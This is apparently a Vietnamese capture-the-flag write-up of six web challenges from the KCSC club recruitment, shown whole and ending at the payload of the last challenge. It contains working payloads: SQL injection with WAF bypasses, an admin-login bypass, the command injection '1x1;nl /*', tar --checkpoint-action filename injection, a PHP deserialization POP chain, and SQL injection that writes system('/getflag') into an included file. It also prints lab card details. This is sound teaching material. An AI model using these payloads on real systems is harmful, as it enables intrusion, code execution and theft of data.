---
title: KCSC Recruitment 2027
description: Six web security challenges from KCSC Club's recruitment for new members.
challengeCount: 6
date: 2026-12-20
order: 1
---

## Challenge: click2flag (Easy)

### 1. Tổng quan

Bài cung cấp một giao diện web có chức năng click kèm multiplier, khi click đủ 10,000,000 lần thì server sẽ cho chúng ta flag.

Vulnerability: `Business Logic`.

### 2. Phân tích

Challenge cung cấp cho ta 2 files chính là `app.js` và `server.js`. Sau khi xem xét qua thì `app.js` đa phần xử lý frontend, do đó ta sẽ tập trung vào phân tích và khai thác `server.js`.

**Một số API route mà server cung cấp:**
- GET `/api/state`: Dùng để kiểm tra stats hiện tại của client.
- POST `/api/click`: Dùng để click (có áp dụng ratelimit, tránh spam request/autoclick)
- POST `/api/sync`: Dùng để đồng bộ dữ liệu khi client gặp sự cố như mất kết nối.

**Phân tích chi tiết từng API:**
- Ở API `/api/state` chỉ trả response, không có input nên ta chỉ có thể thu thập được stats hiện tại của client.
![Phản hồi API /api/state của challenge click2flag](../../assets/writeups/kcsc-2027-click2flag-1.png)

- Ở API `/api/click`, dữ liệu đầu vào là `multiplier`, nhưng dữ liệu đầu vào được validate khá kỹ (có cơ chế ratelimit và kiểm tra xem multiplier có thuộc TIERS hay không).
![Kiểm tra dữ liệu đầu vào của API /api/click](../../assets/writeups/kcsc-2027-click2flag-2.png)

- Ở API `/api/sync`, dữ liệu đầu vào là `total` và `receipt`, dùng để đặt giá trị `clicks=total` (clicks là stat tổng điểm click hiện tại của client) khi xác thực receipt thành công. API có validate `total` nhưng chưa thật sự kiểm soát được giá trị `total` này có chính xác với số liệu thực tế hay không.
![Kiểm tra dữ liệu đầu vào của API /api/sync](../../assets/writeups/kcsc-2027-click2flag-3.png)
Code chỉ kiểm tra rằng `total` phải là số nguyên, lớn hơn hoặc bằng stat `clicks`, đồng thời `total` không được vượt quá `clicks * OFFLINE_FACTOR + OFFLINE_GRACE`. Do chưa xác minh kỹ giá trị đầu vào nên ta có thể chỉnh giá trị `total` như ý ta muốn, miễn là nó đáp ứng được các validation kia.

### 3. Khai thác

Đầu tiên ta cần GET `/api/state` để lấy thông tin `receipt` hiện tại của mình, sau đó dùng `receipt` đó chèn vào JSON body HTTP request đến POST `/api/sync` và thực hiện tinh chỉnh giá trị `total`.

![Request GET /api/state để lấy receipt hiện tại](../../assets/writeups/kcsc-2027-click2flag-4.png)

![Request POST /api/sync với total và receipt đã chỉnh sửa](../../assets/writeups/kcsc-2027-click2flag-5.png)

Mỗi một lần dùng POST `/api/sync` thì server sẽ tạo ra một `receipt` mới cho client, do đó ta cần thay thế `receipt` mới vào lần sync tiếp theo. Cứ lặp lại như thế và tăng giá trị `total` dần dần cho đến khi đủ 10,000,000 lần!

![Flag của challenge click2flag](../../assets/writeups/kcsc-2027-click2flag-6.png)

> **Flag:** `KCSC{0ffl1n3_cl1ck5_57111_c0un7_6d9c0e2ca88b}`

---

## Challenge: PorschePayday (Easy)

### 1. Tổng quan

Bài cung cấp một website về xe, có chức năng tìm kiếm và hiển thị thông tin như id, model, description, etc,...

Vulnerability: `SQL Injection`.

### 2. Phân tích

Đọc source `app.py` thì ta thấy đa phần các chức năng có query database đều được chống injection bằng cách tham số hóa khá tốt, nhưng chức năng tìm kiếm (query `?q`) mặc dù có WAF nhưng vẫn chưa được tham số hóa nên ta có thể inject payload vào đây.

Trong chức năng tìm kiếm có sử dụng code WAF sau:
```python
BLOCKED_KEYWORDS = [
    "select",
    "union",
    "from",
    "where",
    "order",
    "group_concat",
    "information_schema",
]

QUERY_MAX_LENGTH = 200

def waf_check(q: str) -> str | None:
    if len(q) > QUERY_MAX_LENGTH:
        return "Search query too long"

    for kw in BLOCKED_KEYWORDS:
        if kw in q:
            return "Forbidden: Invalid characters detected"

    if " " in q:
        return "Forbidden: Invalid characters detected"

    if "--" in q:
        return "Forbidden: Invalid characters detected"

    return None
```
Nghĩa là ta không thể nhập câu truy vấn có các ký tự trong `BLOCKED_KEYWORDS` hoặc `khoảng trắng` hoặc `--` hoặc độ dài câu truy vấn vượt quá `200 ký tự`.

Tuy nhiên, WAF có phân biệt `ký tự hoa thường` đối với BLOCKED_KEYWORDS, do đó ta có thể viết full hoa hoặc chèn ký tự hoa vào. Bên cạnh đó, ta có thể bypass `khoảng trắng` bằng ký tự `TAB` (bấm nút TAB trên bàn phím) và bypass `--` bằng `#`.

Để lấy được flag thì ta cần gửi request đến API route POST `/checkout/<int:car_id>` (mua xe) và phải vượt qua được tất cả các điều kiện kiểm tra bên trong nó. Các điều kiện cần đáp ứng là:
- `card_number` phải hợp lệ và tồn tại trong `BANK`.
- `cardholder_name` phải khớp với `account["holder"]`.
- `expiry_date` phải khớp với `account["exp"]`.
- `cvv` phải khớp với `account["cvv"]`.
- `amount` phải bé hơn hoặc bằng `account["balance"]`.

Vậy ta cần phải tìm một account có thể đáp ứng tất cả các điều kiện trên và sử dụng account đó để mua xe.

### 3. Khai thác

Câu lệnh truy vấn gốc phía server:
```sql
SELECT id, model, series, price, horsepower, image_url FROM cars WHERE model LIKE '%{q}%' OR series LIKE '%{q}%'
```
Câu lệnh truy vấn gốc có 6 cột, và sử dụng LIKE trong WHERE với 2 dấu % đã được chèn sẵn.

Đầu tiên ta cần phải xem cấu trúc của database này như thế nào thông qua câu lệnh truy vấn sau:
```sql
abc%'	UNION	SELECT	null,table_name,null,null,null,null	FROM	INFORMATION_SCHEMA.TABLES	WHERE	TABLE_SCHEMA=DATABASE()#
```
Ta thu được các tables sau trong database:
- cars
- customers
- gift_cards
- payment_records
- reviews
- service_records
- staff
- test_drives
![Danh sách bảng trong database của PorschePayday](../../assets/writeups/kcsc-2027-porschepayday-1.png)

Ta sẽ đoán các table nào nên được khai thác và thử liệt kê các cột bên trong table đó xem có cột nào giá trị có thể khai thác được không.

Bắt đầu với `customers` vì trông nó có vẻ sẽ chứa thông tin khách hàng, nhưng khi query xong thì không có thông tin nào giá trị nên thử chuyển qua `payment_records`, câu lệnh truy vấn như sau:
```sql
abc%'	UNION	SELECT	null,column_name,null,null,null,null	FROM	INFORMATION_SCHEMA.COLUMNS	WHERE	TABLE_NAME='payment_records'#
```
Ta thu được tất cả các thông tin ta cần để mua một chiếc xe mà ta đã liệt kê lúc ban đầu (amount, card_number, cardholder_name, cvv, expiry_date)
![Danh sách cột của bảng payment_records](../../assets/writeups/kcsc-2027-porschepayday-2.png)

Ta đã biết được tên các cột ta cần phải khai thác, giờ ta phải liệt kê các cột đó ra để xem nội dung bên trong. Câu lệnh truy vấn là:
```sql
abc%'	UNION	SELECT	expiry_date,cardholder_name,card_number,amount,cvv,null	FROM	payment_records#
```
Ở đây ta cần phải chú ý thứ tự vị trí của các cột sẽ được hiển thị để biết chính xác nội dung nào trên trang web là tương ứng với nội dung của cột nào.
Nếu dùng câu truy vấn trên thì `expiry_date=id`, `cardholder_name=model`, `card_number=series`, `amount=price`, `cvv=horsepower`, `null=image_url`, hoặc có một mẹo để rút ra kết luận nhanh rằng chúng ta cần lấy thông tin của người nào bằng cách ta sẽ hiển thị chỉ nội dung cột `amount` và `cardholder_name`, ai có amount lớn hơn số tiền chiếc xe chúng ta cần mua (hoặc đơn giản là cao nhất) thì ta sẽ lấy thông tin người đó.
```sql
abc%'	UNION	SELECT	null,cardholder_name,null,amount,null,null	FROM	payment_records#
```
![Kết quả truy vấn cardholder_name và amount](../../assets/writeups/kcsc-2027-porschepayday-3.png)
Kết quả cho thấy rằng `cardholder_name='DIETER KRAUS'` là người có amount cao nhất, vì thế ta sẽ chọn lấy thông tin của người này.

Tiếp tục truy vấn thông tin của `cardholder_name='DIETER KRAUS'` (dùng WHERE LIKE để né WAF chặn khoảng trắng trong string; hoặc cách đơn giản khác là cứ liệt kê các cột ra rồi lấy nội dung trong cái khung section đó là được):
```sql
abc%'	UNION	SELECT	null,expiry_date,card_number,cvv,null,null	FROM	payment_records	WHERE	cardholder_name	LIKE	'DIE%'#
```
![Thông tin thẻ của DIETER KRAUS](../../assets/writeups/kcsc-2027-porschepayday-4.png)
Tổng kết lại ta thu được các thông tin sau:
- Card number: `4024007163298713`.
- Card holder name: `DIETER KRAUS`.
- Expiry date: `12/30`.
- CVV: `917`.
- Balance: `$209,000`.

Bây giờ đã có đủ thông tin cần thiết để mua xe, ta sẽ truy cập vào trang checkout để mua xe với thông tin của người đó, ta sẽ thu được flag.
![Mua xe thành công và nhận flag PorschePayday](../../assets/writeups/kcsc-2027-porschepayday-5.png)

> **Flag:** `KCSC{1_just_b0ught_a_p0rsch3_w1th_sqli_0a6xrzcj04}`

---

## Challenge: pika2 (Medium)

### 1. Tổng quan

Bài cung cấp một website hiển thị các ảnh về Pokemon và cho phép ta resize các ảnh đó.

Vulnerabilities: `Information Disclosure`, `SQL Injection`, `OS Command Injection`.

### 2. Phân tích

Challenge cung cấp cho ta 2 files chính là `app.py` và `db.py`. Tệp `app.py` chứa các code xử lý các logic chính còn `db.py` dùng để chứa code init và query database.

**Một số API route mà server cung cấp:**
- `/freeflag`: Khi ta gửi request vào route này kèm theo query `secret` bất kỳ thì server sẽ set cho ta một JWT Cookie với nội dung là flag fragment 1.
- `/login`: Tính năng đăng nhập, yêu cầu client nhập `username` và `password` để đăng nhập vào website. Nhưng phần truy vấn SQL lại không có cơ chế chống Injection, từ đây ta có thể lợi dụng lỗ hổng `SQL Injection` để đăng nhập vào tài khoản admin mà không cần phải biết mật khẩu của tài khoản admin là gì.
- `/admin`: Truy cập vào admin page với quyền admin sẽ lấy được flag fragment 2.
- `/admin/resize`: Chức năng resize các ảnh trang trí trong admin page. Có một số xác thực như: Cần quyền admin để dùng, độ dài ký tự `size` không được vượt 9 và phải dùng format `YxZ` để đáp ứng regex `[0-9]+x[0-9]+`.

Phân tích vào sâu hơn trong chức năng resize thì ta sẽ nhận ra có lỗ hổng `OS Command Injection`:
```python
command = shlex.join(
    [sys.executable, str(RESIZE_SCRIPT), str(MEME_DIR / sample["filename"]), str(output)]
) + f" {size}"

result = subprocess.run(
    command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=10
)
```

Code tạo lệnh shell và nối các phần lại với nhau thông qua `shlex.join` và gán vào biến command, ta có thể hình dung một cách chạy lệnh tương tự khác ở shell bash là `python resize_image.py <path> <output> <size>`. 

Sau đó truyền biến command vào subprocess để chạy với arg `shell=True` (có thể thực hiện như shell bash bình thường, tức là các ký tự nối lệnh trên Linux như `;`, `&&`,... có thể hoạt động ở đây).

### 3. Khai thác

Đầu tiên ta sẽ lấy flag fragment đầu tiên, ta sẽ gửi một request đến `/freeflag` kèm một giá trị bất kỳ cho query `secret`:
![Request đến /freeflag kèm query secret](../../assets/writeups/kcsc-2027-pika2-1.png)
Sau đó ta decode JWT cookie đó ra:
![Decode JWT cookie nhận được từ /freeflag](../../assets/writeups/kcsc-2027-pika2-2.png)
Vậy là đã thu được flag fragment đầu tiên.

Tiếp theo đó ta sẽ đăng nhập vào admin page bằng cách lợi dụng lỗ hổng `SQL Injection`.
```python
@app.route("/login")
def login():
    username = request.args.get("username", None)
    password = request.args.get("password", None)

    if username is None or password is None:
        return "Please provide username and password!"

    user = db.get_user(username)
    if user is None:
        return "User not found", 403

    hashed_password = hashlib.md5(password.encode()).hexdigest()
    if user[1] == hashed_password:
        session["username"] = user[0]
        return "Login successful!"
    else:
        return "Incorrect password!", 403

def get_user(username: str):
    conn = sqlite3.connect("database.db")
    c = conn.cursor()
    c.execute(f"""SELECT * FROM users WHERE username=("{username}")""")
    res = c.fetchone()
    conn.close()
    return res
```
Code login yêu cầu ta phải nhập đủ `username` và `password`, đồng thời `password` cho client nhập sẽ được hash md5 rồi so sánh với password được lưu trong database.
Ở code get_user có thể bị injection, do đó ta sẽ dùng payload sau để bypass admin login:
```sql
") UNION SELECT 'admin','5d41402abc4b2a76b9719d911017c592'-- -
```

`5d41402abc4b2a76b9719d911017c592` là mã hash md5 được hash từ plaintext `hello`

Request login admin sẽ như thế này:
![Request đăng nhập admin bằng SQL Injection](../../assets/writeups/kcsc-2027-pika2-3.png)
Vậy là ta đã login thành công vào admin page, lúc này truy cập `/admin` để lấy flag fragment 2.
![Fragment flag thứ hai trong trang admin pika2](../../assets/writeups/kcsc-2027-pika2-4.png)

Ta đang ở bước cuối cùng, chính là lợi dụng lỗ hổng `OS Command Injection` để tìm mảnh flag còn lại ở đâu. Như đã phân tích phía trên, `/admin/resize` bắt buộc ta phải nhập input theo format `YxZ (ví dụ 1000x1000)`, và độ dài chỉ có tối đa 9 ký tự, vì thế ta phải nhập input như nào đó ngắn nhất có thể và phải đáp ứng điều kiện format trên.

Đầu tiên là cần điều tra xem flag fragment còn lại đang nằm ở đâu bằng cách dùng lệnh `ls /` để xem các data đang ở `/`:
![Liệt kê thư mục gốc bằng lệnh ls /](../../assets/writeups/kcsc-2027-pika2-5.png)

Ta thấy có tệp `flag` ở `/`. Vậy thì ta sẽ tìm cách đọc nó, do là `size` bị giới hạn tối đa 9 ký tự nên ta không thể dùng lệnh cat, vì nó sẽ vượt giới hạn ký tự `1x1;cat /flag`.

Lúc này thay vì dùng `/flag` thì ta có thể dùng `/*` (wildcard) để đọc tất cả các file có vị trí xuất phát từ `/`, nhưng nếu ghép lại full thì vẫn vượt 1 ký tự `1x1;cat /*`.

Sử dụng lệnh `nl` ([Number lines of files](https://linuxcommand.org/lc3_man_pages/nl1.html)) để thay cho `cat`. Payload cuối cùng ta sử dụng cho size là `size=1x1;nl /*`
![Payload size=1x1;nl /* và flag hiển thị](../../assets/writeups/kcsc-2027-pika2-6.png)

> **Flag:** `KCSC{p1k4_tr4d3d_4dm1n_r1ght5_f0r_c00k135_257a1eb4b6ebd75c}`

---

## Challenge: Đan Các (Medium)

### 1. Tổng quan

Bài cung cấp một website luyện đan tu tiên, ta có thể upload file (nguyên liệu) để server tiến hành thực hiện "luyện đan" (upload và lưu trữ file), sau đó sẽ "thu đan" (đóng gói lại bằng tar) và gửi cho client tải về.

Vulnerabilities: `Tar Wildcard Injection (Argument Injection)`, `File Upload`.

### 2. Phân tích

Challenge cung cấp cho ta khá nhiều files, trong đó file chính mà ta sẽ khai thác chính là `app.py`

**Một số API route mà server cung cấp:**
- `/upload`: Dùng để upload file lên để server lưu trữ.
- `/s/<sid>`: Liệt kê các files mà client đã upload lên.
- `/s/<sid>/backup`: Thực hiện backup và gửi file tar cho client tải về.

Khi gặp một challenge nào đó liên quan đến upload file thì ta nghĩ ngay đến File Upload, nhưng khi một file mã độc được upload lên rồi thì nó sẽ thực thi như thế nào thì đó mới chính là vấn đề.

![Giao diện challenge Đan Các](../../assets/writeups/kcsc-2027-dan-cac-1.png)

Phân tích kỹ vào `/s/<sid>/backup` thì ta thấy lệnh mà server sẽ thực thi là `tar cf ../backup.tar *`.

![Lệnh tar cf ../backup.tar * trong source](../../assets/writeups/kcsc-2027-dan-cac-2.png)

Format lệnh tar: `tar [args] <dest> <sources>`.

Tham số `c` nghĩa là yêu cầu tar đóng gói file, còn tham số `f` là sẽ đặt tên cho file được đóng gói đó là `../backup.tar` (tên file ở đây có áp dụng lùi thư mục bằng `../`)

Phần sources sử dụng dấu `*` (wildcard), và cũng chính vì sử dụng wildcard `*` nên đây chính là điểm chúng ta cần lợi dụng để khai thác lỗ hổng `Wildcard Injection`. Nó cũng giống như khi ta dùng lệnh ở linux, ví dụ như `cat /fla*`, lệnh này nghĩa là đọc hết tất cả các file ở `/` có tên bắt đầu bằng `fla`, điều này nghĩa là các file ở `/` có tên là `fla`, `flag`, `flagg`, `flaz`,... sẽ đều được đọc hết `(tương đương cat /fla, cat /flag, cat /flagg, cat /flaz,...)`.

Tương tự với lệnh `tar`, khi dùng `tar cf ../backup.tar *` nghĩa là nó sẽ quét tất cả các file ở thư mục làm việc hiện tại, tạo thành danh sách rồi thực thi trong 1 lệnh tar duy nhất. Ví dụ như `tar cf ../backup.tar a.txt`, `tar cf ../backup.tar b.txt`,... **Quan sát kỹ thì tên của file được đóng gói chính là input data!**. Vậy vấn đề cần đặt ra là có thể kết hợp gì giữa upload và tar wildcard này để khai thác hệ thống? Hay chính lệnh tar này cũng có thể thực hiện lệnh hệ thống không?

Lệnh `tar` có một số args hỗ trợ chúng ta làm điều này (https://www.gnu.org/software/tar/manual/html_section/All-Options.html), đó chính là `--checkpoint=<number>` và `--checkpoint-action=<action>`. Nó giống như chúng ta cấu hình "bộ lịch" cho tar mỗi khi xử lý (read/write) `<number>` records từ archive, nói đơn giản là cứ xử lý `<number>` records thì nó sẽ thực thi `<action>` một lần.

Ví dụ `tar cf ../backup.tar * --checkpoint=1 --checkpoint-action=exec=echo hit` nghĩa là cứ mỗi 1 record thì tar sẽ thực thi `echo hit` một lần, từ đây ta sẽ lợi dụng để chạy file mã độc mà ta đã upload lên.

Đọc kỹ source challenge cung cấp thì ta thấy trong tệp `start.sh` có chạy code tạo file flag ở `/root/flag.txt` và gán quyền `0400`, kết hợp với file hạ quyền `dropuser.c` và SUID trong Dockerfile. Đồng thời cũng có một file ELF Binary `readflag` được build và đặt ở `/` -> Kết hợp lại là ta sẽ dùng file binary `readflag` để đọc file `flag.txt` -> Ta cần phải chạy file `readflag`.

### 3. Khai thác

Ta cần chuẩn bị 3 file với tên như sau để upload:
![Ba file dùng để khai thác tar wildcard injection](../../assets/writeups/kcsc-2027-dan-cac-3.png)

2 file đầu dùng để biến nó thành args cho tar khi tar quét đến nó. File thứ 2 nghĩa là nó sẽ thực thi lệnh `bash shell.sh` (chạy các lệnh trong tệp `shell.sh`)

Nội dung trong file `shell.sh`: `bash -c '/readflag'`. Dùng để chạy file elf binary ở `/` có tên là `readflag`.

Thực hiện upload cả 3 file lên theo thứ tự `--checkpoint=1` -> `--checkpoint-action=exec=bash shell.sh` -> `shell.sh`:
![Upload thành công ba file khai thác](../../assets/writeups/kcsc-2027-dan-cac-4.png)

Response trả về cho ta url `/s/0e59bf7ad4b747a5bef4b8d4fe3bf499`. Lúc này file mã độc đã nằm trên server, bây giờ ta cần server thực hiện lệnh tar để kích hoạt các file mã độc:
![Kích hoạt tar và nhận flag qua tham số debug](../../assets/writeups/kcsc-2027-dan-cac-5.png)
Lưu ý nếu dùng BurpSuite thì ta cần phải thêm tham số `?debug` để server trả về cho ta `result.stdout` của lệnh tar vừa thực thi (tương đương xem `Nhật ký lò` trên giao diện).
```python
if 'debug' in request.args:
    # A browser gets a nice page, tools like curl get plain text.
    if 'text/html' in request.headers.get('Accept', ''):
        return render_template('debug.html', sid=sid, command=command, output=result.stdout)
    return Response('$ ' + command + '\n' + result.stdout, mimetype='text/plain')
return send_file(os.path.join(session_dir, 'backup.tar'), as_attachment=True, download_name='backup.tar')
```

> **Flag:** `KCSC{w1ldc4rd_1s_a_tr1ckysp1r1t_d04daab2b70fd244}`

---

## Challenge: Ghost Admin (Medium)

### 1. Tổng quan

Bài cung cấp một website quản lý backup và có khả năng restore.

Vulnerabilities: `Authentication`, `PHP Deserialization`.

### 2. Phân tích

Challenge cung cấp rất nhiều files, nhưng ta cần chú ý và phân tích trọng tâm file `public/restore.php`, `app/waf.php` và `app/classes.php`.

Tệp `index.php` dùng để đăng nhập vào tài khoản `guest:guest123`. Khi đăng nhập thành công thì ta sẽ được redirect đến `/dashboard.php`. Trong dashboard, ta được preview các bản backup, và trong mỗi bản backup sẽ có nút Restore, nhưng khi click vào thì không có quyền admin để làm điều này.

Phân tích trong file `public/restore.php` thì ta thấy phía server lấy **raw query string** (chưa được decode url) để đưa vào WAF `(app/waf.php)` kiểm tra. Ban đầu em cứ nghĩ vấn đề là làm sao để bypass hàm waf_error để có thể dùng tham số `restore_mode=admin`, sau một thời gian search và phân tích đủ kiểu từ `query string length`, `explode` đến `array_pad` thì cũng không có kết quả.

Thực chất lỗ hổng mà ta có thể khai thác nằm ở `$_SERVER['QUERY_STRING']` và `parse_str($rawQuery, $params);`, ta sẽ lợi dụng cách WAF xử lý raw query string và cách hàm parse_str xử lý tham số, từ đó ta có thể tạo hoặc ghi đè một/nhiều biến giá trị mà ta muốn (https://medium.com/@nyomanpradipta120/php-query-string-parser-vulnerability-cc6f0a8b206).

```php
$rawQuery = $_SERVER['QUERY_STRING'] ?? '';

$wafError = waf_error($rawQuery);
if ($wafError !== null) {
    show_error('WAF', 'Yêu cầu bị chặn', $wafError);
}

parse_str($rawQuery, $params);
$mode = $params['restore_mode'] ?? 'preview';
```

`parse_str` cần chuyển mọi tham số thành tên biến hợp lệ, vì vậy khi chuỗi truy vấn được phân tích, nó thực hiện hai việc chính:
- Loại bỏ khoảng trắng ở đầu.
- Chuyển đổi một số ký tự thành dấu gạch dưới.

Danh sách đầy đủ các ký tự mà `parse_str` chuyển thành `_` gồm:
- Khoảng trắng ` `
- Dấu chấm `.`
- Ngoặc vuông mở `[`
- Nhiều ký tự khác (ASCII từ 128-159).

Ví dụ khi nhập query string là `restore[mode=admin` thì khi query đó được đưa vào WAF, nó vẫn sẽ giữ nguyên bản raw vì server sử dụng code `$_SERVER['QUERY_STRING']`, điều này có thể bypass `key=restore_mode` và `value=admin` trong WAF. Sau khi bypass được WAF, raw query string đó sẽ được `parse_str` xử lý thành `restore_mode=admin` và từ đó lấy được quyền admin.

Tiếp theo đó, ta nhận ra trong phần code cuối có liên quan đến `PHP Deserialization` thông qua hàm `unserialize` với các args được cấu hình là `allowed_classes=true` và `max_depth=32` (cho phép khởi tạo mọi class và cho phép lồng tối đa 32 objects/arrays).

Lúc này nhìn qua code ở `app/classes.php`, đây chính là phần ta sẽ tận dụng để khai thác `PHP Deserialization`.

```php
class AuditEntry
{
    public $message;

    public function __destruct()
    {
        if (!is_object($this->message) || !method_exists($this->message, 'render')) {
            return;
        }

        $rendered = htmlspecialchars($this->message->render(), ENT_QUOTES, 'UTF-8');

        echo '<pre class="audit">[audit] ' . $rendered . '</pre>';
    }
}

class PreviewTemplate
{
    public $document;

    public function render(): string
    {
        return 'Preview: ' . $this->document;
    }

    public function __toString(): string
    {
        return $this->render();
    }
}

class DiskDocument
{
    public $path;

    public function __toString(): string
    {
        if ($this->path === '' || !is_file($this->path)) {
            return '[document missing]';
        }

        $content = @file_get_contents($this->path, false, null, 0, 8192);
        return $content === false ? '[document missing]' : $content;
    }
}
```

Class `PreviewTemplate` và `DiskDocument` đều có một magic method là `__toString()`, ở class `AuditEntry` có `__destruct()`. Để code có thể tự kích hoạt được thì ta sẽ chọn `AuditEntry` làm mở đầu, sau đó nối 2 class còn lại vào để khai thác đọc flag ở `/flag.txt` (Dockerfile).

Trong `PreviewTemplate` có hàm `render()` chuyển `$this->document` thành string và ghép vào chuỗi `Preview:` (điều này có nghĩa là magic method `__toString()` sẽ được kích hoạt). Vậy lúc này ta sẽ khởi tạo object `DiskDocument` với path là `/flag.txt` và gán vào `document` của `PreviewTemplate`, điều này nghĩa là nó sẽ thực thi `__toString()` của `DiskDocument` và nối vào chuỗi `Preview: ` trong `PreviewTemplate`, sau đó hàm `render()` của `PreviewTemplate` sẽ được gọi trong `AuditEntry` và hiển thị lên cho client.

### 3. Khai thác

Đầu tiên ta cần phải đăng nhập vào website với tài khoản `guest:guest123` được cung cấp. Sau đó vào trang preview backup để bypass admin rồi thực thi restore backup.

Dùng payload `?restore[mode=admin` để bypass WAF và cho `parse_str` xử lý thành `restore_mode=admin` đáp ứng với yêu cầu trong code của `restore.php`.
![Bypass WAF để vào giao diện restore admin](../../assets/writeups/kcsc-2027-ghost-admin-1.png)

Lúc này ta đã vào được giao diện cuối cùng và sẽ tiến hành khai thác `PHP Deserialization` với code như sau:
```php
<?php
class AuditEntry
{
    public $message;

    public function __destruct()
    {
        if (!is_object($this->message) || !method_exists($this->message, 'render')) {
            return;
        }

        $rendered = htmlspecialchars($this->message->render(), ENT_QUOTES, 'UTF-8');

        echo '<pre class="audit">[audit] ' . $rendered . '</pre>';
    }
}

class PreviewTemplate
{
    public $document;

    public function render(): string
    {
        return 'Preview: ' . $this->document;
    }

    public function __toString(): string
    {
        return $this->render();
    }
}

class DiskDocument
{
    public $path;

    public function __toString(): string
    {
        if ($this->path === '' || !is_file($this->path)) {
            return '[document missing]';
        }

        $content = @file_get_contents($this->path, false, null, 0, 8192);
        return $content === false ? '[document missing]' : $content;
    }
}

$disk = new DiskDocument();
$disk->path = '/flag.txt';

$preview = new PreviewTemplate();
$preview->document = $disk;

$audit = new AuditEntry();
$audit->message = $preview;

echo base64_encode(serialize($audit));
?>
```
Do trong code restore có sử dụng decode base64 nên kết quả khi đã serialize cũng phải encode base64 để nó hoạt động đúng với logic code của nhau.
Output của chúng ta khi chạy code phía trên là: `TzoxMDoiQXVkaXRFbnRyeSI6MTp7czo3OiJtZXNzYWdlIjtPOjE1OiJQcmV2aWV3VGVtcGxhdGUiOjE6e3M6ODoiZG9jdW1lbnQiO086MTI6IkRpc2tEb2N1bWVudCI6MTp7czo0OiJwYXRoIjtzOjk6Ii9mbGFnLnR4dCI7fX19`.
Dùng output này để truyền vào input thì ta sẽ được flag.
![Gửi payload PHP deserialization và nhận flag](../../assets/writeups/kcsc-2027-ghost-admin-2.png)

> **Flag:** `KCSC{byp455_w4f_4nd_p0p_ch41n_7hu_v1_dun6_kh0n6_n400_01612b7d43308b42}`

---


## Challenge: screening (Hard)

### 1. Tổng quan

Bài cung cấp một website tuyển thành viên, có danh sách các ứng cử viên và có thể xem chi tiết profile của từng người.

Vulnerabilities: `SQL Injection`, `PHP Code Injection`.

### 2. Phân tích

Challenge cung cấp cho ta khá nhiều files, trong đó file chính mà ta sẽ khai thác chính là `lib.php` và `profile.php`.

Trong `lib.php`, mọi request đều được kiểm tra thông qua WAF `global_filter($_REQUEST)` với regex là `[^a-zA-Z0-9\/\-]` (chỉ cho phép `a-z`, `A-Z`, `0-9`, `/`, `-`). Nhưng code sử dụng `$_REQUEST` để lấy tham số đầu vào nên ta có thể lợi dụng cơ chế của chính nó để bypass WAF (https://www.php.net/manual/en/reserved.variables.request.php). Tận dụng cách ghi đè value khi trùng key trong request để cho WAF xử lý một giá trị khác với giá trị ta nhập vào chức năng.
Trong container, ta xem thử cấu hình của `request_order` và `variables_order` bằng lệnh `php -i | grep -E "request_order|variables_order"`:
![Cấu hình request_order và variables_order trong container](../../assets/writeups/kcsc-2027-screening-1.png)
Do `request_order` không có giá trị nên PHP sẽ dùng `variables_order` để dựng `$_REQUEST`, với giá trị `EGPCS` nghĩa là nó sẽ xử lý 1 request với thứ tự là GET -> POST -> COOKIE, nếu có cùng key thì nó sẽ lấy value của key ở thứ tự phía sau cùng (key sau ghi đè key trước cho `$_REQUEST`). 

Ví dụ ta có thể tạo 1 request với 2 giá trị ref khác nhau như sau:
```http
POST /profile.php?ref=xxx HTTP/1.1
Host: localhost:20012
Content-Type: application/x-www-form-urlencoded

ref=yyy
```
Nếu server sử dụng `$_GET['ref']` và `$_REQUEST` thì `$_REQUEST` sẽ áp dụng config và từ đó lấy giá trị `ref` của `POST` để xử lý và hoàn toàn bỏ qua bước kiểm tra giá trị `ref` của `GET`. Từ đó ta có thể gửi request GET với tham số ref tự do mà không bị server kiểm soát.

Tiếp đó, ta thấy có lỗ hổng `SQL Injection` ở câu truy vấn profile:
```sql
$profile_ref = addslashes($_GET['ref']);
$sql = "SELECT * FROM profile WHERE id=$profile_ref";
$result = $conn->query($sql);
$profile = $result->fetch_assoc();
```

Phần code `include` file trail được lưu trữ theo session_id:
```php
$trail_file = "var/trail/{$session_id}.php";
if (file_exists($trail_file)) {
    guard_trail($trail_file);
    include $trail_file;
} else {
    $records = [];
}
```

Phần code ghi nội dung vào file `/var/www/html/var/trail/<session_id>.php` dựa vào kết quả truy vấn của SQL. Lưu ý là ở phần code load dữ liệu vào `$records` có cơ chế de-duplicate dựa trên `id`.
```php
$record = [
        'id' => $profile['id'],
        'ho_ten' => $profile['ho_ten'],
        'anh_the' => $profile['anh_the'],
        'diem' => $profile['diem'],
        'timestamp' => $timestamp
];

$duplicate = false;
foreach ($records as $existing_record) {
    if ($existing_record['id'] == $record['id']) {
        $duplicate = true;
        break;
    }
}

if (!$duplicate) {
    $records = array_filter($records, function ($record) use ($timestamp) {
        return ($timestamp - $record['timestamp']) <= 900;
    });

    $records[] = $record;
}

$file_content = "<?php\n\$records = array (\n";
foreach ($records as $record) {
    $file_content .= "  array (\n";
    $file_content .= "    'id' => '{$record['id']}',\n";
    $file_content .= "    'ho_ten' => '{$record['ho_ten']}',\n";
    $file_content .= "    'anh_the' => '{$record['anh_the']}',\n";
    $file_content .= "    'diem' => '{$record['diem']}',\n";
    $file_content .= "    'timestamp' => {$record['timestamp']},\n";
    $file_content .= "  ),\n";
}
$file_content .= ");\n";

file_put_contents($trail_file, $file_content, LOCK_EX);
```
Ở trong file được ghi nội dung vào, ta để ý dữ liệu nhận vào là `id`, `ho_ten`, `anh_the`, `diem`, tất cả đều nằm trong quote và hoàn toàn không được kiểm tra xem dữ liệu có thật sự hợp lệ hay không, mà dữ liệu này được lấy từ câu truy vấn SQL, do đó ta có thể tận dụng `SQL Injection` để thay đổi nó thành PHP code để `include` thực thi lệnh hệ thống chạy file `/getflag`.

### 3. Khai thác

Đầu tiên ta cần tạo tài khoản bất kỳ để đăng nhập vào website. Sau đó gửi request đến `profile.php` với `ref` là payload khai thác SQL giúp chèn code vào file trail để server thực thi nó.

Câu truy vấn gốc:
```sql
$sql = "SELECT * FROM profile WHERE id=$profile_ref";
```
Ở table `profile` có 9 cột nên ta sẽ sử dụng UNION SELECT tương đương với 9 cột với payload như sau (ta chèn PHP code vào cột `id`):
```sql
0 UNION SELECT 0x272e73797374656d28222f676574666c616722292e27,null,null,null,null,null,null,null,null
```
`0x272e73797374656d28222f676574666c616722292e27` là mã hex được convert qua từ plaintext `'.system("/getflag").'`.
